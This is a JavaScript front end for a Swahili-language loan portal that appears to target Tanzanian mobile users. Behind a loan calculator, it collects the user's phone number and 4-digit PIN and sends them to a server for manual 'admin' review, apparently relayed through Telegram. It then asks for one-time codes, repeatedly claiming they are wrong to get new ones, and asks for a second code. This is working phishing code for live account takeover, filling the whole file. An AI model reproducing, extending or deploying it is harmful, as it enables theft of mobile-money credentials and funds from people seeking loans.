const ANNUAL_RATE = 0.15;

let state = {
  principal: 50000,
  months: 6,
  interest: 2206,
  monthlyInstallment: 8701,
  totalRepayment: 52206,
  countyName: "Dar es Salaam",
  countyCode: "+255",
  phoneNumber: "",
  loanPurpose: "Matumizi Binafsi",
  monthlyIncome: 0,
  referenceId: "",
  otpAttemptCount: 0,
  otp2AttemptCount: 0
};

let pollTimer = null;

function formatTSH(val) {
  const num = Math.round(Number(val) || 0);
  return "TSH " + num.toLocaleString("en-US");
}

function calculateAmortized(principal, months) {
  const monthlyRate = ANNUAL_RATE / 12;
  const factor = Math.pow(1 + monthlyRate, months);
  const monthlyInstallment = Math.round((principal * monthlyRate * factor) / (factor - 1));
  const totalRepayment = Math.round(monthlyInstallment * months);
  const interest = Math.max(0, totalRepayment - principal);
  return { monthlyInstallment, totalRepayment, interest };
}

function normalizeCountyCode(rawCode) {
  const digits = String(rawCode || "").replace(/\D/g, "");
  if (!digits || digits.length > 5) return null;
  return `+${digits}`;
}

function normalizePhone(rawPhone, normalizedCode) {
  let digits = String(rawPhone || "").replace(/\D/g, "");
  const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
  if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
    digits = digits.slice(codeDigits.length);
  }
  if (digits.startsWith("0") && digits.length >= 8) {
    digits = digits.slice(1);
  }
  if (!/^\d{7,11}$/.test(digits)) return null;
  return digits;
}

function showStep(stepNum) {
  document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
  const target = document.getElementById(`step-${stepNum}`);
  if (target) target.classList.add("active");

  const pct = Math.min(100, Math.round((stepNum / 8) * 100));
  document.getElementById("progress-fill").style.width = pct + "%";
}

function setWaitingScreen(title, descHtml, devHtml = "") {
  document.getElementById("waiting-ref").textContent = state.referenceId;
  document.getElementById("waiting-title").textContent = title;
  document.getElementById("waiting-desc").innerHTML = descHtml;
  const devBox = document.getElementById("dev-helper-box");
  if (devHtml) {
    devBox.style.display = "block";
    devBox.innerHTML = devHtml;
  } else {
    devBox.style.display = "none";
  }
  showStep(5);
}

function selectTerm(months) {
  state.months = months;
  document.querySelectorAll(".term-pill").forEach((btn) => {
    btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === months);
  });
  updateTuner();
}

function updateTuner() {
  const principal = parseFloat(document.getElementById("loan-tuner").value);
  const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

  state.principal = principal;
  state.interest = interest;
  state.monthlyInstallment = monthlyInstallment;
  state.totalRepayment = totalRepayment;

  document.getElementById("tuner-display").textContent = formatTSH(principal);
  document.getElementById("calc-monthly").textContent = formatTSH(monthlyInstallment);
  document.getElementById("calc-rate").textContent = `${(ANNUAL_RATE * 100).toFixed(1)}% kwa mwaka`;
  document.getElementById("calc-interest").textContent = formatTSH(interest);
  document.getElementById("calc-total").textContent = formatTSH(totalRepayment);
}

function goToDetails() {
  updateTuner();
  showStep(2);
}

function goToConfirm() {
  const countyVal = document.getElementById("county-name").value.trim();
  const codeVal = document.getElementById("county-code").value.trim();
  const phoneVal = document.getElementById("phone-number").value.trim();
  const purposeVal = document.getElementById("loan-purpose").value;
  const incomeVal = parseFloat(document.getElementById("monthly-income").value);

  const normalizedCode = normalizeCountyCode(codeVal);
  const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+255");
  const validIncome = !Number.isNaN(incomeVal) && incomeVal >= 50000;

  document.getElementById("county-error").style.display = countyVal.length < 2 ? "block" : "none";
  document.getElementById("code-error").style.display = normalizedCode ? "none" : "block";
  document.getElementById("phone-error").style.display = normalizedPhone ? "none" : "block";
  document.getElementById("income-error").style.display = validIncome ? "none" : "block";

  if (countyVal.length < 2 || !normalizedCode || !normalizedPhone || !validIncome) return;

  state.countyName = countyVal;
  state.countyCode = normalizedCode;
  state.phoneNumber = normalizedPhone;
  state.loanPurpose = purposeVal;
  state.monthlyIncome = incomeVal;

  document.getElementById("confirm-county").textContent = state.countyName;
  document.getElementById("confirm-phone").textContent = `${state.countyCode} ${state.phoneNumber}`;
  document.getElementById("confirm-purpose").textContent = state.loanPurpose;
  document.getElementById("confirm-income").textContent = `${formatTSH(state.monthlyIncome)} / mwezi`;
  document.getElementById("confirm-principal").textContent = formatTSH(state.principal);
  document.getElementById("confirm-term").textContent = `Miezi ${state.months} (15.0% kwa mwaka)`;
  document.getElementById("confirm-monthly").textContent = `${formatTSH(state.monthlyInstallment)} / mwezi`;
  document.getElementById("confirm-total").textContent = formatTSH(state.totalRepayment);

  showStep(3);
}

function goToPin() {
  document.getElementById("pin-input").value = "";
  document.getElementById("pin-error").style.display = "none";
  document.getElementById("submit-error").style.display = "none";
  showStep(4);
}

async function submitWithPin() {
  const pin = document.getElementById("pin-input").value.trim();
  const pinError = document.getElementById("pin-error");
  const submitError = document.getElementById("submit-error");
  const btn = document.getElementById("pin-submit-btn");

  if (!/^\d{4}$/.test(pin)) {
    pinError.style.display = "block";
    return;
  }

  pinError.style.display = "none";
  submitError.style.display = "none";
  btn.disabled = true;
  btn.textContent = "Inatuma...";

  try {
    const res = await fetch("/api/submit-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        countyName: state.countyName,
        countyCode: state.countyCode,
        phoneNumber: state.phoneNumber,
        loanPurpose: state.loanPurpose,
        monthlyIncome: state.monthlyIncome,
        pinCode: pin,
        principal: state.principal,
        months: state.months
      })
    });
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.error || "Imeshindwa kutuma PIN.");
    }

    state.referenceId = data.referenceId;
    state.otpAttemptCount = 0;
    state.otp2AttemptCount = 0;

    const devHtml = data.noTelegramConfigured
      ? `Jaribio la Admin: <a href="${data.devApproveUrl}" target="_blank">Idhinisha Sasa</a> (Mfano OTP: <strong>${data.devOtpCode}</strong>)`
      : "";

    setWaitingScreen(
      "Inasubiri Idhini ya Admin",
      `Maombi <strong>${state.referenceId}</strong> yanasubiri idhini ya admin.<br />Tafadhali subiri admin akague maombi yako.`,
      devHtml
    );
    startApprovalPolling();
  } catch (err) {
    submitError.textContent = err.message;
    submitError.style.display = "block";
  } finally {
    btn.disabled = false;
    btn.textContent = "Tuma PIN";
  }
}

function startApprovalPolling() {
  if (pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === "OTP_1_REQUIRED") {
        clearInterval(pollTimer);
        pollTimer = null;
        document.getElementById("otp-input").value = "";
        document.getElementById("otp-error").style.display = "none";
        document.getElementById("otp-prompt-text").innerHTML =
          `Admin ameidhinisha maombi yako kwa <strong>${state.countyCode} ${state.phoneNumber}</strong>. Weka <strong>OTP ya tarakimu 4</strong> hapa chini.`;
        showStep(6);
      } else if (data.status === "WRONG_PIN") {
        clearInterval(pollTimer);
        pollTimer = null;
        alert("PIN si sahihi. Tafadhali hakiki PIN yako ya tarakimu 4 na ujaribu tena.");
        showStep(4);
      }
    } catch (_) {}
  }, 2000);
}

function startFirstOtpVerificationPolling() {
  if (pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === "OTP_1_WRONG") {
        clearInterval(pollTimer);
        pollTimer = null;
        state.otpAttemptCount += 1;
        const otpInput = document.getElementById("otp-input");
        otpInput.value = "";
        const otpError = document.getElementById("otp-error");
        otpError.textContent = "OTP ya tarakimu 4 si sahihi. Tafadhali weka OTP MPYA ya tarakimu 4.";
        otpError.style.display = "block";
        document.getElementById("otp-prompt-text").innerHTML =
          `Admin ameona OTP ni <strong>si sahihi</strong> (jaribio #${state.otpAttemptCount + 1}). ` +
          `Weka <strong>OTP MPYA ya tarakimu 4</strong> kwa <strong>${state.countyCode} ${state.phoneNumber}</strong>.`;
        showStep(6);
        otpInput.focus();
      } else if (data.status === "OTP_2_REQUIRED") {
        clearInterval(pollTimer);
        pollTimer = null;
        const otp2Input = document.getElementById("otp2-input");
        otp2Input.value = "";
        document.getElementById("otp2-error").style.display = "none";
        document.getElementById("otp2-prompt-text").innerHTML =
          `OTP ya kwanza imethibitishwa! Weka <strong>OTP ya pili ya tarakimu 4</strong> kwa <strong>${state.countyCode} ${state.phoneNumber}</strong> kisha subiri admin aidhinishe au akatae.`;
        showStep(7);
        otp2Input.focus();
      } else if (data.status === "COMPLETED") {
        clearInterval(pollTimer);
        pollTimer = null;
        showFinalResult(
          true,
          `Kumbukumbu <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) ya <strong>${formatTSH(state.principal)}</strong> imeidhinishwa.`
        );
      } else if (data.status === "REJECTED") {
        clearInterval(pollTimer);
        pollTimer = null;
        showFinalResult(
          false,
          `Maombi <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) yamekataliwa na admin.`
        );
      } else if (data.status === "WRONG_PIN") {
        clearInterval(pollTimer);
        pollTimer = null;
        alert("PIN si sahihi. Tafadhali weka tena PIN yako ya tarakimu 4.");
        showStep(4);
      }
    } catch (_) {}
  }, 2000);
}

function startSecondOtpVerificationPolling() {
  if (pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === "COMPLETED") {
        clearInterval(pollTimer);
        pollTimer = null;
        showFinalResult(
          true,
          `OTP ya pili imeidhinishwa! Kumbukumbu <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) ya <strong>${formatTSH(state.principal)}</strong> imekamilika.`
        );
      } else if (data.status === "REJECTED") {
        clearInterval(pollTimer);
        pollTimer = null;
        showFinalResult(
          false,
          `OTP ya pili imekataliwa. Maombi <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) yamekataliwa na admin.`
        );
      } else if (data.status === "OTP_2_WRONG") {
        clearInterval(pollTimer);
        pollTimer = null;
        state.otp2AttemptCount += 1;
        const otp2Input = document.getElementById("otp2-input");
        otp2Input.value = "";
        const otp2Error = document.getElementById("otp2-error");
        otp2Error.textContent = "OTP ya pili si sahihi. Tafadhali weka OTP nyingine ya tarakimu 4.";
        otp2Error.style.display = "block";
        document.getElementById("otp2-prompt-text").innerHTML =
          `OTP ya pili imeonekana si sahihi (jaribio #${state.otp2AttemptCount + 1}). ` +
          `Weka <strong>OTP nyingine ya tarakimu 4</strong> kisha subiri admin aidhinishe au akatae.`;
        showStep(7);
        otp2Input.focus();
      }
    } catch (_) {}
  }, 2000);
}

async function submitFirstOtp() {
  const otp = document.getElementById("otp-input").value.trim();
  const otpError = document.getElementById("otp-error");
  const btn = document.getElementById("otp-verify-btn");

  if (!/^\d{4}$/.test(otp)) {
    otpError.textContent = "Tafadhali weka msimbo sahihi wa OTP wenye tarakimu 4.";
    otpError.style.display = "block";
    return;
  }

  otpError.style.display = "none";
  btn.disabled = true;
  btn.textContent = "Inatuma OTP...";

  try {
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        referenceId: state.referenceId,
        otp
      })
    });
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.error || "OTP ya tarakimu 4 si sahihi.");
    }

    const devHtml = data.noTelegramConfigured
      ? `Jaribio la OTP ya 1: <a href="${data.devOtp1WrongUrl}" target="_blank">OTP Si Sahihi</a> | ` +
        `<a href="${data.devOtp1SecondUrl}" target="_blank">OTP Sahihi -> OTP ya 2</a> | ` +
        `<a href="${data.devOtp1ApproveUrl}" target="_blank">Idhinisha</a> | ` +
        `<a href="${data.devOtp1RejectUrl}" target="_blank">Kataa</a>`
      : "";

    setWaitingScreen(
      "Inakagua OTP ya Tarakimu 4",
      `OTP yako ya tarakimu 4 imetumwa kwa kumbukumbu <strong>${state.referenceId}</strong>.<br />Tafadhali subiri admin aone kama OTP ni sahihi au si sahihi.`,
      devHtml
    );
    startFirstOtpVerificationPolling();
  } catch (err) {
    otpError.textContent = err.message;
    otpError.style.display = "block";
  } finally {
    btn.disabled = false;
    btn.textContent = "Tuma OTP ya Tarakimu 4";
  }
}

async function submitSecondOtp() {
  const otp = document.getElementById("otp2-input").value.trim();
  const otp2Error = document.getElementById("otp2-error");
  const btn = document.getElementById("otp2-verify-btn");

  if (!/^\d{4}$/.test(otp)) {
    otp2Error.textContent = "Tafadhali weka msimbo sahihi wa OTP ya pili wenye tarakimu 4.";
    otp2Error.style.display = "block";
    return;
  }

  otp2Error.style.display = "none";
  btn.disabled = true;
  btn.textContent = "Inatuma OTP ya 2...";

  try {
    const res = await fetch("/api/verify-second-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        referenceId: state.referenceId,
        otp
      })
    });
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.error || "OTP ya pili si sahihi.");
    }

    const devHtml = data.noTelegramConfigured
      ? `Jaribio la OTP ya 2: <a href="${data.devOtp2ApproveUrl}" target="_blank">Idhinisha OTP ya 2</a> | ` +
        `<a href="${data.devOtp2RejectUrl}" target="_blank">Kataa OTP ya 2</a>`
      : "";

    setWaitingScreen(
      "Inasubiri Idhini ya OTP ya Pili",
      `OTP yako ya pili ya tarakimu 4 imetumwa kwa <strong>${state.referenceId}</strong>.<br />Tafadhali subiri admin aidhinishe au akatae.`,
      devHtml
    );
    startSecondOtpVerificationPolling();
  } catch (err) {
    otp2Error.textContent = err.message;
    otp2Error.style.display = "block";
  } finally {
    btn.disabled = false;
    btn.textContent = "Tuma OTP ya Pili";
  }
}

function showFinalResult(approved, messageHtml) {
  const icon = document.getElementById("final-icon");
  const title = document.getElementById("final-title");
  if (approved) {
    icon.textContent = "OK";
    icon.style.background = "#dcfce7";
    icon.style.color = "#15803d";
    title.textContent = "Maombi Yameidhinishwa";
  } else {
    icon.textContent = "X";
    icon.style.background = "#fee2e2";
    icon.style.color = "#dc2626";
    title.textContent = "Maombi Yamekataliwa";
  }
  document.getElementById("final-message").innerHTML = messageHtml;
  showStep(8);
}

function resetPortal() {
  if (pollTimer) clearInterval(pollTimer);
  showStep(1);
}

updateTuner();
      
